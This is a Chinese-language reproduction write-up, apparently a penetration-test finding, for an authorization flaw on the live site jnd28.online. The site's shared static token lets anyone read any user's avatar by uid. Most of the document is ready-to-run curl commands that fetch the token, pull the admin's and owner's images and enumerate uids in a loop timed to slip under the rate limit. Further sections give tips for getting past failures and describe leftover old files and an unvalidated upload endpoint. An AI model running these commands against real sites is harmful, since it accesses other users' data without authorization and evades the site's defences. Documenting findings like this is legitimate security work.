# Zenith 飞投(jnd28)：/u/ 与 /a/ 静态头像路由仅凭共享 tk 越权按 uid 枚举读取任意用户头像

## 前置条件
- 无需任何账号。访问目标首页（https://jnd28.online/）即被 `Set-Cookie: tk=<共享令牌>`（全站共享静态令牌，所有访客相同）；也可不加 Cookie、直接在 URL 上带 `?k=<tk>`。
- 目标路由：`GET /u/u{uid}.{ext}` 与 `GET /a/u{uid}.{ext}`（/a/ 与 /u/ 同源、同一批文件、同一鉴权）。ext 实测见 jpg/png/webp。

## 鉴权判据（先做对照，确认判定标准）
1. 无 tk：`GET /u/u20.jpg`（无 Cookie、无 k）→ `401 {"error":"unauthorized"}`
2. 仅用户会话：`Cookie: us=<owner 会话 token>`（无 tk）→ 401 ⇒ 路由只认 tk，不认用户登录态
3. 仅 `?k=<tk>`：无任何 Cookie → 200 ⇒ 鉴权 = 共享 tk，与用户身份完全无关

## 复现命令
```bash
T=https://jnd28.online
TK=$(curl -sk --noproxy '*' -D - -o /dev/null $T/ | grep -io 'tk=[^;]*' | head -1 | cut -d= -f2)   # 现取勿硬编码，tk 可能轮换

# 读 admin(id=20) 头像（真实 JPEG）
curl -sk --noproxy '*' -D - "$T/u/u20.jpg?k=$TK" -o u20.bin
# → 200 Content-Type: image/jpeg  Content-Length: 338，文件头 FFD8FFE0 0010 4A46 4946 (JFIF)

# 读 owner(id=24) 头像
curl -sk --noproxy '*' "$T/u/u24.jpg?k=$TK"        # → 200 20B "OWNER_SELF_NORMAL_OK"

# /a/ 前缀同一批文件
curl -sk --noproxy '*' "$T/a/u24.jpg?k=$TK"        # → 200 20B 同一文件

# uid 顺序枚举（404 = 该 uid 无此扩展名头像，即有效 uid 判据）
for i in $(seq 1 60); do
  curl -sk --noproxy '*' -o /dev/null -w "$i %{http_code} %{size_download}\n" "$T/u/u$i.jpg?k=$TK"
  sleep 1.5   # 请求间隔 ≥1.5s，避免触发目标限速
done
```

## 判据
- `200` + `Content-Type: image/*` + 体积非 0 ⇒ 跨用户头像读取成立
- `404` ⇒ 该 uid 无此扩展名头像（不存在的 u21.jpg / u9999.png 实测均 404，枚举侧信息有效）
- `401 {"error":"unauthorized"}` ⇒ tk 缺失或失效，重新 GET / 取新 tk

## 实测记录（2026-11-04，本机 macOS curl 直连 --noproxy，间隔≥1.5s，task#26 finding_id=132 verified）
1. 无 Cookie 无 k：GET /u/u20.jpg → 401 {"error":"unauthorized"}
2. 仅 `?k=<tk>`（无任何 Cookie）：GET /u/u20.jpg → 200 338B image/jpeg（头 FFD8FFE0 0010 4A46 4946 JFIF，真实 JPEG）
3. 仅 `?k=<tk>`：GET /u/u24.jpg → 200 20B "OWNER_SELF_NORMAL_OK"
4. 仅 Cookie us=<owner token>（无 tk）：GET /u/u20.jpg → 401，证明路由只认 tk 不认用户会话
5. GET /a/u24.jpg?k=<tk> → 200 20B 同一文件（/a/ 与 /u/ 同源）
6. 旧文件残留：用户换头像（换扩展名）后 u20.png（12B "PNGTEST-MARK"）与 u20.webp（23B）仍 200 可读；不存在的 u21.jpg/u9999.png → 404（uid 枚举有效）；/u/、/a/ 目录本身 404 无列表

## 失败时的常见原因
- tk 轮换/失效：重新 GET / 取新 tk；`?k=` 与 `Cookie: tk=` 双路均可用
- 触发限速：请求间隔 <1.5s 可能被限速，加 sleep 或换时段
- 目录无列表：GET /u/、/a/ → 404，无法列目录，只能按 `u{uid}.{ext}` 猜文件名
- 扩展名不对：用户可能换过头像扩展名，对同一 uid 依次试 jpg/png/webp（旧扩展名文件可能仍残留可读）

## 附加发现（放大影响）
- 残留泄露：换头像扩展名后旧文件不删除（u20.png/u20.webp 仍 200），历史头像内容可继续拉取
- avatar 上传端不校验内容（任意文本可伪装 .jpg 落盘，见同任务 file-upload 条目 / finding 128），配合本读端 = 跨用户头像/任意文本内容泄露
